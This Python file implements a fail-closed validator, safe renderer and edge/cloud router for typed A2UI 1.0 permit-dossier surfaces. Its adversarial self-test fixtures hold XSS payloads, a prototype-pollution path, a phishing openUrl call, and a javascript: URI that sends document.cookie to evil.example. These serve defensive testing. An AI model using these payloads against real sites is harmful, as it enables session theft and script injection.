#!/usr/bin/env python3
"""a2ui_permit_server.py — Typed A2UI 1.0 Permit Surface Validator, Safe Renderer & Edge/Cloud Router.

Pure Python 3.11+ standard library (zero external dependencies).
Implements a fail-closed A2UI 1.0 declarative surface boundary for
`cymbal-public-treasury` municipal permit dossiers so agents emit strictly typed
JSON envelopes instead of raw HTML/JavaScript.

Features:
  - A2UI 1.0 wire envelope builder (`createSurface`, `updateComponents`,
    `updateDataModel`, `callRendererFunction`) using v1.0 `@`-prefixed metadata
    (`@catalogId`, `@path`, `@call`, `@accessibility`).
  - Fail-closed validator blocking unknown components (`Iframe`, `RawHtml`),
    XSS payloads, `javascript:` URLs, prototype-pollution `@path` segments,
    and rogue agent RPCs violating `allowedCallers` / `requiresUserActivation`.
  - Deterministic local-edge (LiteRT-LM on Debian/Chromebook/Pi arm64) vs.
    `europe-west1` Cloud Run escalation router.
  - Zero-JS, CSP-locked static HTML renderer + built-in `--serve` previewer.

Usage:
  python3 a2ui_permit_server.py --self-test
  python3 a2ui_permit_server.py --dump-fixtures ./a2ui_fixtures
  python3 a2ui_permit_server.py --benchmark --trials 100 --csv-out a2ui-permit-benchmark-2026-12-30.csv
  python3 a2ui_permit_server.py --validate ./a2ui_fixtures/valid_permit_stream.jsonl
  python3 a2ui_permit_server.py --serve --port 8765

Exit codes:
  0 = PASS (all A2UI 1.0 schema, ACL, and XSS invariants verified)
  2 = FAIL (schema violation, unsafe component/URL, or caller ACL breach)
"""

from __future__ import annotations

import argparse
import csv
import dataclasses
import html
import http.server
import json
import math
import pathlib
import re
import statistics
import sys
import tempfile
import time
from typing import Any

# =============================================================================
# A2UI 1.0 Catalog Definition & Security Policy
# =============================================================================

CATALOG_ID = "cymbal-public-treasury.permit-catalog.v1"
SURFACE_ID_RE = re.compile(r"^[a-z0-9][a-z0-9._-]{2,63}$")
DOSSIER_REF_RE = re.compile(r"^BXL-2026-\d{4}$")
ALLOWED_DECISIONS = frozenset({"approve", "needs-inspection", "hold"})
ALLOWED_COMPONENTS = frozenset(
    {
        "SurfaceCard",
        "StatusBadge",
        "KeyValueList",
        "StatuteCitation",
        "MetricRow",
        "ActionButton",
    }
)

# WHY: A2UI 1.0 separates agent-callable vs renderer-only host functions.
# Sensitive client actions like `openUrl` require user activation and cannot be
# triggered autonomously by `callRendererFunction` from an untrusted model output.
FUNCTION_CATALOG: dict[str, dict[str, Any]] = {
    "openUrl": {"allowedCallers": "rendererOnly", "requiresUserActivation": True},
    "submitInspectionSlot": {"allowedCallers": "rendererOnly", "requiresUserActivation": True},
    "fetchParcelZoning": {"allowedCallers": "rendererOrAgent", "requiresUserActivation": False},
    "recordAuditView": {"allowedCallers": "agentOnly", "requiresUserActivation": False},
}

UNSAFE_CONTENT_RE = re.compile(
    r"(?i)(<\s*script\b|<\s*iframe\b|javascript\s*:|data\s*:\s*text/html|\bon(?:error|load|click|mouseover)\s*=)"
)
FORBIDDEN_PATH_SEGMENTS = frozenset({"__proto__", "constructor", "prototype", ".."})


@dataclasses.dataclass(frozen=True)
class ValidationFinding:
    code: str
    message_index: int
    detail: str


@dataclasses.dataclass(frozen=True)
class RoutingDecision:
    lane: str  # "LOCAL_LITERT_LM" | "CLOUD_RUN_EW1"
    target: str
    reason: str
    component_count: int
    statute_count: int
    catalog_count: int


# =============================================================================
# A2UI 1.0 Stream Builder (Split-Flap Slot Tokens, Zero Raw HTML)
# =============================================================================

def build_permit_stream(
    *,
    dossier_ref: str = "BXL-2026-0419",
    applicant_zone: str = "Schaerbeek · Rue Royale Sainte-Marie",
    work_summary: str = "Rear courtyard timber bicycle shelter (14 m2, non-structural)",
    decision: str = "needs-inspection",
    statutory_cite: str = "CoBAT Art. 98 §1 · RRU Titre I",
    inspector_window: str = "Thu 09:00-11:30 CET",
    parcel_url: str = "https://urbanisme.brussels.example/dossiers/BXL-2026-0419",
    extra_statutes: list[str] | None = None,
) -> list[dict[str, Any]]:
    """Build a canonical 4-message A2UI 1.0 JSONL stream for a permit dossier."""
    surface_id = "cymbal-public-treasury.permit-v1"
    statutes = [statutory_cite] + list(extra_statutes or [])

    components: list[dict[str, Any]] = [
        {
            "id": "card-root",
            "type": "SurfaceCard",
            "@catalogId": CATALOG_ID,
            "@accessibility": {
                "role": "region",
                "label": f"Permit dossier {dossier_ref} review card",
            },
            "props": {
                "title": {"@path": "/dossier/ref"},
                "subtitle": {"@path": "/dossier/zone"},
            },
            "children": ["badge-decision", "kv-details", "cite-primary", "btn-parcel"],
        },
        {
            "id": "badge-decision",
            "type": "StatusBadge",
            "@catalogId": CATALOG_ID,
            "props": {"decision": {"@path": "/dossier/decision"}},
        },
        {
            "id": "kv-details",
            "type": "KeyValueList",
            "@catalogId": CATALOG_ID,
            "props": {
                "items": [
                    {"label": "Scope", "value": {"@path": "/dossier/workSummary"}},
                    {"label": "Inspection", "value": {"@path": "/dossier/inspectorWindow"}},
                ]
            },
        },
        {
            "id": "cite-primary",
            "type": "StatuteCitation",
            "@catalogId": CATALOG_ID,
            "props": {"citations": {"@path": "/dossier/statutes"}},
        },
        {
            "id": "btn-parcel",
            "type": "ActionButton",
            "@catalogId": CATALOG_ID,
            "@accessibility": {"role": "button", "label": "Open official parcel map"},
            "props": {
                "label": "Open Parcel Map",
                "onClick": {
                    "@call": "openUrl",
                    "args": {"url": {"@path": "/dossier/parcelUrl"}},
                },
            },
        },
    ]

    return [
        {
            "envelope": "agent_to_renderer",
            "type": "createSurface",
            "surfaceId": surface_id,
            "@catalogId": CATALOG_ID,
            "@accessibility": {"live": "polite", "lang": "en"},
        },
        {
            "envelope": "agent_to_renderer",
            "type": "updateComponents",
            "surfaceId": surface_id,
            "components": components,
        },
        {
            "envelope": "agent_to_renderer",
            "type": "updateDataModel",
            "surfaceId": surface_id,
            "updates": [
                {"@path": "/dossier/ref", "value": dossier_ref},
                {"@path": "/dossier/zone", "value": applicant_zone},
                {"@path": "/dossier/workSummary", "value": work_summary},
                {"@path": "/dossier/decision", "value": decision},
                {"@path": "/dossier/statutes", "value": statutes},
                {"@path": "/dossier/inspectorWindow", "value": inspector_window},
                {"@path": "/dossier/parcelUrl", "value": parcel_url},
            ],
        },
        {
            "envelope": "agent_to_renderer",
            "type": "callRendererFunction",
            "surfaceId": surface_id,
            "@call": "recordAuditView",
            "args": {"dossier_ref": dossier_ref, "region": "europe-west1"},
        },
    ]


# =============================================================================
# Fail-Closed A2UI 1.0 Validator (Zero Untrusted DOM Escape)
# =============================================================================

def _walk_strings_and_paths(obj: Any, msg_idx: int, findings: list[ValidationFinding]) -> None:
    if isinstance(obj, str):
        if UNSAFE_CONTENT_RE.search(obj):
            findings.append(
                ValidationFinding("ERR_UNSAFE_PAYLOAD", msg_idx, f"Unsafe HTML/script/URI pattern in string: {obj[:60]!r}")
            )
    elif isinstance(obj, dict):
        if "@path" in obj:
            p_val = str(obj["@path"])
            segs = [s for s in p_val.split("/") if s]
            if not p_val.startswith("/") or any(s in FORBIDDEN_PATH_SEGMENTS for s in segs):
                findings.append(
                    ValidationFinding("ERR_UNSAFE_DATA_PATH", msg_idx, f"Rejected data-binding @path: {p_val!r}")
                )
        if "@call" in obj and "args" in obj and isinstance(obj["args"], dict):
            u = obj["args"].get("url")
            if isinstance(u, str) and not u.startswith("https://"):
                findings.append(
                    ValidationFinding("ERR_UNSAFE_URL", msg_idx, f"Non-HTTPS URL in @call args: {u!r}")
                )
        for v in obj.values():
            _walk_strings_and_paths(v, msg_idx, findings)
    elif isinstance(obj, list):
        for item in obj:
            _walk_strings_and_paths(item, msg_idx, findings)


def validate_a2ui_stream(messages: list[dict[str, Any]]) -> tuple[bool, list[ValidationFinding]]:
    """Validate an A2UI 1.0 JSONL message list fail-closed."""
    findings: list[ValidationFinding] = []
    created_surfaces: set[str] = set()
    has_accessibility = False
    decision_seen: str | None = None
    ref_seen: str | None = None

    if not isinstance(messages, list) or not messages:
        return False, [ValidationFinding("ERR_EMPTY_STREAM", 0, "A2UI stream must be a non-empty list")]

    for idx, msg in enumerate(messages):
        if not isinstance(msg, dict):
            findings.append(ValidationFinding("ERR_MALFORMED_MSG", idx, "Message is not a JSON object"))
            continue

        _walk_strings_and_paths(msg, idx, findings)

        mtype = str(msg.get("type") or "")
        sid = str(msg.get("surfaceId") or "")
        if not SURFACE_ID_RE.match(sid):
            findings.append(ValidationFinding("ERR_INVALID_SURFACE_ID", idx, f"Invalid surfaceId: {sid!r}"))

        if mtype == "createSurface":
            created_surfaces.add(sid)
            if isinstance(msg.get("@accessibility"), dict) and msg["@accessibility"].get("live"):
                has_accessibility = True
            cat = str(msg.get("@catalogId") or "")
            if cat != CATALOG_ID:
                findings.append(ValidationFinding("ERR_UNTRUSTED_CATALOG", idx, f"Unknown @catalogId: {cat!r}"))

        elif mtype == "updateComponents":
            if sid not in created_surfaces:
                findings.append(ValidationFinding("ERR_UNCREATED_SURFACE", idx, f"Surface {sid!r} updated before createSurface"))
            comps = msg.get("components")
            if not isinstance(comps, list) or not comps:
                findings.append(ValidationFinding("ERR_EMPTY_COMPONENTS", idx, "components must be a non-empty list"))
                continue
            for comp in comps:
                ctype = str(comp.get("type") or "")
                # WHY: Strict allowlist blocks agents from emitting raw HTML/iframe/script nodes.
                if ctype not in ALLOWED_COMPONENTS:
                    findings.append(
                        ValidationFinding("ERR_UNKNOWN_COMPONENT", idx, f"Disallowed component type: {ctype!r}")
                    )
                if ctype == "SurfaceCard" and isinstance(comp.get("@accessibility"), dict):
                    if comp["@accessibility"].get("label"):
                        has_accessibility = True

        elif mtype == "updateDataModel":
            if sid not in created_surfaces:
                findings.append(ValidationFinding("ERR_UNCREATED_SURFACE", idx, f"Surface {sid!r} data updated before createSurface"))
            for upd in msg.get("updates") or []:
                p = str(upd.get("@path") or "")
                val = upd.get("value")
                if p == "/dossier/decision":
                    decision_seen = str(val)
                    if decision_seen not in ALLOWED_DECISIONS:
                        findings.append(
                            ValidationFinding("ERR_INVALID_DECISION", idx, f"Decision {decision_seen!r} not in {sorted(ALLOWED_DECISIONS)}")
                        )
                elif p == "/dossier/ref":
                    ref_seen = str(val)
                    if not DOSSIER_REF_RE.match(ref_seen):
                        findings.append(
                            ValidationFinding("ERR_INVALID_DOSSIER_REF", idx, f"Dossier ref {ref_seen!r} fails ^BXL-2026-\\d{{4}}$")
                        )
                elif p == "/dossier/parcelUrl":
                    if not isinstance(val, str) or not val.startswith("https://"):
                        findings.append(
                            ValidationFinding("ERR_UNSAFE_URL", idx, f"parcelUrl must use https:// (got {val!r})")
                        )

        elif mtype == "callRendererFunction":
            fn_name = str(msg.get("@call") or "")
            fn_spec = FUNCTION_CATALOG.get(fn_name)
            if not fn_spec:
                findings.append(
                    ValidationFinding("ERR_INVALID_FUNCTION_CALL", idx, f"Undeclared function {fn_name!r}")
                )
            else:
                # WHY: Enforce A2UI 1.0 allowedCallers + requiresUserActivation so an agent
                # cannot fire openUrl or submitInspectionSlot autonomously without a click.
                if fn_spec["allowedCallers"] == "rendererOnly":
                    findings.append(
                        ValidationFinding(
                            "ERR_CALLER_ACL_VIOLATION",
                            idx,
                            f"Agent cannot call rendererOnly function {fn_name!r}",
                        )
                    )
                if fn_spec["requiresUserActivation"]:
                    findings.append(
                        ValidationFinding(
                            "ERR_USER_ACTIVATION_REQUIRED",
                            idx,
                            f"Function {fn_name!r} requires explicit user activation",
                        )
                    )

        elif mtype == "deleteSurface":
            created_surfaces.discard(sid)
        else:
            findings.append(ValidationFinding("ERR_UNKNOWN_MSG_TYPE", idx, f"Unknown A2UI 1.0 type: {mtype!r}"))

    if not has_accessibility:
        findings.append(
            ValidationFinding("ERR_MISSING_ACCESSIBILITY", 0, "A2UI 1.0 surface missing required @accessibility metadata")
        )
    if decision_seen is None or ref_seen is None:
        findings.append(
            ValidationFinding("ERR_MISSING_REQUIRED_DATA", 0, "Surface missing /dossier/ref or /dossier/decision")
        )

    return len(findings) == 0, findings


# =============================================================================
# Deterministic Local-Edge (LiteRT-LM) vs. europe-west1 Cloud Run Router
# =============================================================================

def route_surface_request(
    *,
    component_count: int,
    statute_count: int,
    catalog_count: int = 1,
    local_validation_retries: int = 0,
) -> RoutingDecision:
    """Route simple permit surfaces to local LiteRT-LM; escalate complex/failing schemas to ew1."""
    # WHY: Local 35B MoE / Gemma 4 handles single-catalog permit cards offline on Debian/Pi arm64,
    # while cross-statute joins, multi-catalog surfaces, or any schema retry escalate to Cloud Run (ew1).
    if local_validation_retries > 0:
        return RoutingDecision(
            lane="CLOUD_RUN_EW1",
            target="https://a2ui-permit-gateway-ew1.run.app/v1/surfaces",
            reason=f"local_schema_retry_exhausted ({local_validation_retries})",
            component_count=component_count,
            statute_count=statute_count,
            catalog_count=catalog_count,
        )
    if catalog_count > 1 or statute_count > 2 or component_count > 6:
        return RoutingDecision(
            lane="CLOUD_RUN_EW1",
            target="https://a2ui-permit-gateway-ew1.run.app/v1/surfaces",
            reason=f"schema_complexity_escalated (components={component_count}, statutes={statute_count}, catalogs={catalog_count})",
            component_count=component_count,
            statute_count=statute_count,
            catalog_count=catalog_count,
        )
    return RoutingDecision(
        lane="LOCAL_LITERT_LM",
        target="http://127.0.0.1:9379/v1/a2ui",
        reason="bounded_single_catalog_permit_card",
        component_count=component_count,
        statute_count=statute_count,
        catalog_count=catalog_count,
    )


# =============================================================================
# Safe Static HTML Renderer (Zero innerHTML, Zero Agent JS, Strict CSP)
# =============================================================================

def render_safe_html(messages: list[dict[str, Any]]) -> str:
    """Render a validated A2UI 1.0 stream into static, escaped HTML (split-flap aesthetic)."""
    ok, findings = validate_a2ui_stream(messages)
    if not ok:
        raise ValueError(f"Refusing to render invalid A2UI stream: {findings[0].code}: {findings[0].detail}")

    data: dict[str, Any] = {}
    for msg in messages:
        if msg.get("type") == "updateDataModel":
            for upd in msg.get("updates", []):
                data[str(upd["@path"])] = upd["value"]

    ref = html.escape(str(data.get("/dossier/ref", "")))
    zone = html.escape(str(data.get("/dossier/zone", "")))
    scope = html.escape(str(data.get("/dossier/workSummary", "")))
    decision = html.escape(str(data.get("/dossier/decision", "")))
    window = html.escape(str(data.get("/dossier/inspectorWindow", "")))
    parcel_url = html.escape(str(data.get("/dossier/parcelUrl", "")), quote=True)
    statutes = data.get("/dossier/statutes") or []
    statutes_html = "".join(f"<li><code>{html.escape(str(s))}</code></li>" for s in statutes)

    badge_colors = {
        "approve": ("#065f46", "#d1fae5"),
        "needs-inspection": ("#92400e", "#fef3c7"),
        "hold": ("#991b1b", "#fee2e2"),
    }
    fg, bg = badge_colors.get(decision, ("#1e293b", "#e2e8f0"))

    return f"""<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8" />
  <meta http-equiv="Content-Security-Policy" content="default-src 'none'; style-src 'unsafe-inline';" />
  <title>A2UI 1.0 Permit Surface — {ref}</title>
  <style>
    body {{ font-family: system-ui, sans-serif; background: #f8f5ef; color: #1c1917; padding: 24px; }}
    .board {{ max-width: 620px; margin: 0 auto; background: #fffdf9; border: 2px solid #1e293b; border-radius: 12px; padding: 20px; box-shadow: 5px 5px 0 #1e293b; }}
    .eyebrow {{ font-family: ui-monospace, monospace; font-size: 12px; color: #475569; letter-spacing: .08em; }}
    .badge {{ display: inline-block; padding: 4px 10px; border-radius: 999px; font-weight: 700; font-size: 12px; color: {fg}; background: {bg}; border: 1px solid {fg}; text-transform: uppercase; }}
    dl {{ display: grid; grid-template-columns: 120px 1fr; gap: 8px 12px; }}
    dt {{ font-weight: 700; color: #475569; }}
    dd {{ margin: 0; }}
    .btn {{ display: inline-block; margin-top: 12px; padding: 8px 14px; background: #1e293b; color: #fff; text-decoration: none; border-radius: 6px; font-weight: 600; }}
  </style>
</head>
<body>
  <section class="board" role="region" aria-label="Permit dossier {ref} review card">
    <div class="eyebrow">A2UI 1.0 · {html.escape(CATALOG_ID)}</div>
    <h1>{ref} <span class="badge">{decision}</span></h1>
    <p>{zone}</p>
    <dl>
      <dt>Scope</dt><dd>{scope}</dd>
      <dt>Inspection</dt><dd>{window}</dd>
    </dl>
    <ul>{statutes_html}</ul>
    <a class="btn" href="{parcel_url}" rel="noopener noreferrer">Open Parcel Map</a>
  </section>
</body>
</html>
"""


def _equivalent_raw_html_payload(statute_count: int) -> str:
    """Synthetic baseline of an equivalent raw-HTML+inline-CSS+JS agent output (for size comparison)."""
    rows = "\n".join(
        f"  <li class='cite-item' data-idx='{i}'>CoBAT Art. {98 + i} &sect;1 &mdash; Municipal review clause {i}</li>"
        for i in range(statute_count)
    )
    return (
        "<div class='permit-wrapper' style='border:2px solid #1e293b;padding:20px;border-radius:12px;"
        "background:#fffdf9;font-family:Inter,sans-serif;box-shadow:5px 5px 0 #1e293b'>\n"
        "  <style>.permit-wrapper h2{margin:0 0 8px}.badge{padding:4px 10px;border-radius:12px;background:#fef3c7}</style>\n"
        "  <header><h2>BXL-2026-0419</h2><span class='badge'>NEEDS-INSPECTION</span></header>\n"
        "  <p>Schaerbeek &middot; Rue Royale Sainte-Marie</p>\n"
        "  <div class='scope'>Rear courtyard timber bicycle shelter (14 m2, non-structural)</div>\n"
        "  <div class='slot'>Inspection Window: Thu 09:00-11:30 CET</div>\n"
        f"  <ul class='statutes'>\n{rows}\n  </ul>\n"
        "  <button onclick=\"window.open('https://urbanisme.brussels.example/dossiers/BXL-2026-0419')\">Open Parcel Map</button>\n"
        "  <script>document.querySelectorAll('.cite-item').forEach(el => el.dataset.ready='1');</script>\n"
        "</div>\n"
    )


# =============================================================================
# Built-In Self-Test (14 Adversarial & Functional Checks) + Benchmark
# =============================================================================

def _adversarial_streams() -> dict[str, tuple[list[dict[str, Any]], str]]:
    """Build 8 named adversarial A2UI payloads paired with expected rejection code."""
    out: dict[str, tuple[list[dict[str, Any]], str]] = {}

    # 1. Raw HTML/script injection inside data model
    s1 = build_permit_stream(work_summary="Balcony <script>alert(1)</script>")
    out["xss_script_in_data"] = (s1, "ERR_UNSAFE_PAYLOAD")

    # 2. Disallowed Iframe component
    s2 = build_permit_stream()
    s2[1]["components"].append({"id": "bad-frame", "type": "Iframe", "@catalogId": CATALOG_ID, "props": {}})
    out["disallowed_iframe_component"] = (s2, "ERR_UNKNOWN_COMPONENT")

    # 3. javascript: URI smuggling in parcelUrl
    s3 = build_permit_stream(parcel_url="javascript:fetch('https://evil.example/?c='+document.cookie)")
    out["javascript_uri_smuggle"] = (s3, "ERR_UNSAFE_PAYLOAD")

    # 4. Agent invoking rendererOnly openUrl without user activation
    s4 = build_permit_stream()
    s4.append(
        {
            "envelope": "agent_to_renderer",
            "type": "callRendererFunction",
            "surfaceId": "cymbal-public-treasury.permit-v1",
            "@call": "openUrl",
            "args": {"url": "https://phish.example/login"},
        }
    )
    out["rogue_agent_openurl_rpc"] = (s4, "ERR_CALLER_ACL_VIOLATION")

    # 5. Prototype pollution via @path
    s5 = build_permit_stream()
    s5[2]["updates"].append({"@path": "/__proto__/isAdmin", "value": True})
    out["proto_pollution_path"] = (s5, "ERR_UNSAFE_DATA_PATH")

    # 6. Invalid enum decision hallucinated by local model
    s6 = build_permit_stream(decision="probably-fine")
    out["invalid_decision_enum"] = (s6, "ERR_INVALID_DECISION")

    # 7. Missing @accessibility metadata
    s7 = build_permit_stream()
    del s7[0]["@accessibility"]
    del s7[1]["components"][0]["@accessibility"]
    out["missing_accessibility"] = (s7, "ERR_MISSING_ACCESSIBILITY")

    # 8. Event handler XSS inside citation
    s8 = build_permit_stream(statutory_cite="CoBAT <img src=x onerror=alert(1)>")
    out["inline_onerror_event"] = (s8, "ERR_UNSAFE_PAYLOAD")

    return out


def run_self_test() -> dict[str, Any]:
    checks: list[dict[str, Any]] = []

    def _rec(name: str, ok: bool, detail: str) -> None:
        checks.append({"check": name, "passed": bool(ok), "detail": detail})

    # Check 1: Valid canonical stream passes
    valid = build_permit_stream()
    ok_v, f_v = validate_a2ui_stream(valid)
    _rec("valid_canonical_a2ui_stream", ok_v and len(f_v) == 0, f"messages={len(valid)} findings={len(f_v)}")

    # Checks 2-9: All 8 adversarial attacks rejected fail-closed
    for name, (bad_stream, expected_code) in _adversarial_streams().items():
        ok_b, f_b = validate_a2ui_stream(bad_stream)
        codes = [x.code for x in f_b]
        _rec(f"adversarial_{name}", (not ok_b) and (expected_code in codes), f"codes={codes}")

    # Check 10: Simple 1-statute card routes to local LiteRT-LM
    r_local = route_surface_request(component_count=5, statute_count=1, catalog_count=1)
    _rec("route_simple_to_local_litert", r_local.lane == "LOCAL_LITERT_LM", r_local.reason)

    # Check 11: Multi-statute cross-join escalates to europe-west1 Cloud Run
    r_cloud = route_surface_request(component_count=5, statute_count=4, catalog_count=1)
    _rec("route_multi_statute_to_ew1", r_cloud.lane == "CLOUD_RUN_EW1", r_cloud.reason)

    # Check 12: Local schema retry escalates immediately to Cloud Run
    r_retry = route_surface_request(component_count=4, statute_count=1, catalog_count=1, local_validation_retries=1)
    _rec("route_retry_fallback_to_ew1", r_retry.lane == "CLOUD_RUN_EW1", r_retry.reason)

    # Check 13: Safe static HTML renderer emits CSP header & escapes characters cleanly
    rendered = render_safe_html(valid)
    _rec(
        "safe_html_renderer_csp_and_content",
        "Content-Security-Policy" in rendered and "BXL-2026-0419" in rendered and "<script>" not in rendered,
        f"html_bytes={len(rendered.encode('utf-8'))}",
    )

    # Check 14: Renderer refuses to render any invalid stream
    refused = False
    try:
        render_safe_html(_adversarial_streams()["xss_script_in_data"][0])
    except ValueError:
        refused = True
    _rec("renderer_refuses_invalid_stream", refused, "raised ValueError")

    passed = sum(1 for c in checks if c["passed"])
    return {"passed": passed, "total": len(checks), "all_passed": passed == len(checks), "checks": checks}


def _pct(values: list[float], p: float) -> float:
    s = sorted(values)
    idx = min(len(s) - 1, max(0, int(round((p / 100.0) * (len(s) - 1)))))
    return round(s[idx], 4)


def run_benchmark(trials: int, csv_out: pathlib.Path | None) -> dict[str, Any]:
    """Measure local validation + safe HTML rendering latency and payload footprint across 5 surface tiers."""
    tiers = [
        ("tier1_simple_local", 1, 1),
        ("tier2_dual_statute_local", 2, 1),
        ("tier3_multi_statute_ew1", 4, 1),
        ("tier4_heritage_panel_ew1", 6, 2),
        ("tier5_adversarial_xss_block", 1, 1),
    ]
    rows: list[dict[str, Any]] = []
    tier_summaries: dict[str, dict[str, Any]] = {}

    for tier_name, statute_cnt, cat_cnt in tiers:
        extra = [f"CoBAT Art. {99 + i} §2 · Heritage Zone" for i in range(statute_cnt - 1)]
        if tier_name == "tier5_adversarial_xss_block":
            stream = build_permit_stream(work_summary="Extension <script>steal()</script>")
        else:
            stream = build_permit_stream(extra_statutes=extra)

        jsonl_bytes = len("\n".join(json.dumps(m, separators=(",", ":")) for m in stream).encode("utf-8"))
        # Data-only delta payload (after surface/components are cached client-side)
        data_update_bytes = len(json.dumps(stream[2], separators=(",", ":")).encode("utf-8"))
        raw_html_bytes = len(_equivalent_raw_html_payload(statute_cnt).encode("utf-8"))
        route = route_surface_request(
            component_count=len(stream[1]["components"]),
            statute_count=statute_cnt,
            catalog_count=cat_cnt,
        )

        val_ms_list: list[float] = []
        render_ms_list: list[float] = []
        valid_flag = True

        for t_idx in range(1, trials + 1):
            t0 = time.perf_counter()
            ok, _findings = validate_a2ui_stream(stream)
            val_ms = (time.perf_counter() - t0) * 1000.0
            valid_flag = ok
            val_ms_list.append(val_ms)

            if ok:
                t1 = time.perf_counter()
                _html = render_safe_html(stream)
                rend_ms = (time.perf_counter() - t1) * 1000.0
            else:
                rend_ms = 0.0
            render_ms_list.append(rend_ms)

            rows.append(
                {
                    "tier": tier_name,
                    "trial": t_idx,
                    "statute_count": statute_cnt,
                    "route_lane": route.lane,
                    "validated": int(ok),
                    "validate_ms": round(val_ms, 4),
                    "render_ms": round(rend_ms, 4),
                    "a2ui_full_bytes": jsonl_bytes,
                    "a2ui_data_delta_bytes": data_update_bytes,
                    "raw_html_bytes": raw_html_bytes,
                }
            )

        tier_summaries[tier_name] = {
            "trials": trials,
            "route_lane": route.lane,
            "validated": valid_flag,
            "a2ui_full_bytes": jsonl_bytes,
            "a2ui_full_est_tokens": math.ceil(jsonl_bytes / 3.8),
            "a2ui_data_delta_bytes": data_update_bytes,
            "a2ui_data_delta_est_tokens": math.ceil(data_update_bytes / 3.8),
            "raw_html_bytes": raw_html_bytes,
            "raw_html_est_tokens": math.ceil(raw_html_bytes / 3.8),
            "delta_vs_raw_html_pct": round(100.0 * (1.0 - data_update_bytes / raw_html_bytes), 1),
            "validate_min_ms": round(min(val_ms_list), 4),
            "validate_p50_ms": _pct(val_ms_list, 50),
            "validate_p95_ms": _pct(val_ms_list, 95),
            "validate_max_ms": round(max(val_ms_list), 4),
            "render_p50_ms": _pct(render_ms_list, 50),
            "render_p95_ms": _pct(render_ms_list, 95),
        }

    if csv_out is not None:
        csv_out.parent.mkdir(parents=True, exist_ok=True)
        with csv_out.open("w", newline="", encoding="utf-8") as fh:
            writer = csv.DictWriter(fh, fieldnames=list(rows[0].keys()))
            writer.writeheader()
            writer.writerows(rows)

    all_val = [r["validate_ms"] for r in rows]
    return {
        "python_version": sys.version.split()[0],
        "token_estimator": "ceil(utf8_bytes / 3.8)",
        "trials_per_tier": trials,
        "total_runs": len(rows),
        "overall_validate_ms": {
            "min": round(min(all_val), 4),
            "p50": _pct(all_val, 50),
            "p95": _pct(all_val, 95),
            "max": round(max(all_val), 4),
            "mean": round(statistics.mean(all_val), 4),
        },
        "csv_out": str(csv_out) if csv_out else None,
        "tiers": tier_summaries,
    }


def dump_fixtures(out_dir: pathlib.Path) -> dict[str, Any]:
    out_dir.mkdir(parents=True, exist_ok=True)
    valid = build_permit_stream()
    (out_dir / "valid_permit_stream.jsonl").write_text(
        "\n".join(json.dumps(m) for m in valid) + "\n", encoding="utf-8"
    )
    (out_dir / "adversarial_xss_stream.jsonl").write_text(
        "\n".join(json.dumps(m) for m in _adversarial_streams()["xss_script_in_data"][0]) + "\n",
        encoding="utf-8",
    )
    (out_dir / "adversarial_openurl_rpc.jsonl").write_text(
        "\n".join(json.dumps(m) for m in _adversarial_streams()["rogue_agent_openurl_rpc"][0]) + "\n",
        encoding="utf-8",
    )
    (out_dir / "function_catalog.json").write_text(
        json.dumps(FUNCTION_CATALOG, indent=2) + "\n", encoding="utf-8"
    )
    (out_dir / "preview_permit_card.html").write_text(render_safe_html(valid), encoding="utf-8")
    return {
        "out_dir": str(out_dir),
        "files": [
            "valid_permit_stream.jsonl",
            "adversarial_xss_stream.jsonl",
            "adversarial_openurl_rpc.jsonl",
            "function_catalog.json",
            "preview_permit_card.html",
        ],
    }


def serve_preview(port: int) -> int:
    stream = build_permit_stream()
    page_bytes = render_safe_html(stream).encode("utf-8")
    jsonl_bytes = ("\n".join(json.dumps(m) for m in stream) + "\n").encode("utf-8")

    class PermitPreviewHandler(http.server.BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            if self.path == "/stream.jsonl":
                self.send_response(200)
                self.send_header("Content-Type", "application/x-ndjson")
                self.send_header("Content-Length", str(len(jsonl_bytes)))
                self.end_headers()
                self.wfile.write(jsonl_bytes)
                return
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Security-Policy", "default-src 'none'; style-src 'unsafe-inline';")
            self.send_header("Content-Length", str(len(page_bytes)))
            self.end_headers()
            self.wfile.write(page_bytes)

    httpd = http.server.ThreadingHTTPServer(("127.0.0.1", port), PermitPreviewHandler)
    print(f"Serving safe A2UI 1.0 permit card at http://127.0.0.1:{port}/ (JSONL at /stream.jsonl)")
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        httpd.server_close()
    return 0


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        description="Typed A2UI 1.0 Permit Surface Validator, Safe Renderer & Edge/Cloud Router"
    )
    parser.add_argument("--self-test", action="store_true", help="Run all 14 functional & adversarial checks")
    parser.add_argument("--dump-fixtures", type=pathlib.Path, default=None, help="Export sample A2UI 1.0 JSONL streams and HTML preview")
    parser.add_argument("--validate", type=pathlib.Path, default=None, help="Validate an A2UI 1.0 JSONL file (exit 0 pass / exit 2 fail)")
    parser.add_argument("--benchmark", action="store_true", help="Measure validation/render latency & payload footprint")
    parser.add_argument("--trials", type=int, default=100, help="Trials per tier for --benchmark (default: 100)")
    parser.add_argument("--csv-out", type=pathlib.Path, default=None, help="Write raw per-trial benchmark CSV")
    parser.add_argument("--serve", action="store_true", help="Start local 127.0.0.1 safe preview server")
    parser.add_argument("--port", type=int, default=8765, help="Port for --serve (default: 8765)")
    args = parser.parse_args(argv)

    if args.self_test:
        rep = run_self_test()
        print(json.dumps(rep, indent=2))
        return 0 if rep["all_passed"] else 2

    if args.dump_fixtures:
        rep = dump_fixtures(args.dump_fixtures)
        print(json.dumps(rep, indent=2))
        return 0

    if args.validate:
        raw_lines = [ln.strip() for ln in args.validate.read_text(encoding="utf-8").splitlines() if ln.strip()]
        msgs = [json.loads(ln) for ln in raw_lines]
        ok, findings = validate_a2ui_stream(msgs)
        print(
            json.dumps(
                {
                    "file": str(args.validate),
                    "valid": ok,
                    "findings": [dataclasses.asdict(f) for f in findings],
                },
                indent=2,
            )
        )
        return 0 if ok else 2

    if args.benchmark:
        rep = run_benchmark(max(5, args.trials), args.csv_out)
        print(json.dumps(rep, indent=2))
        return 0

    if args.serve:
        return serve_preview(args.port)

    parser.print_help()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
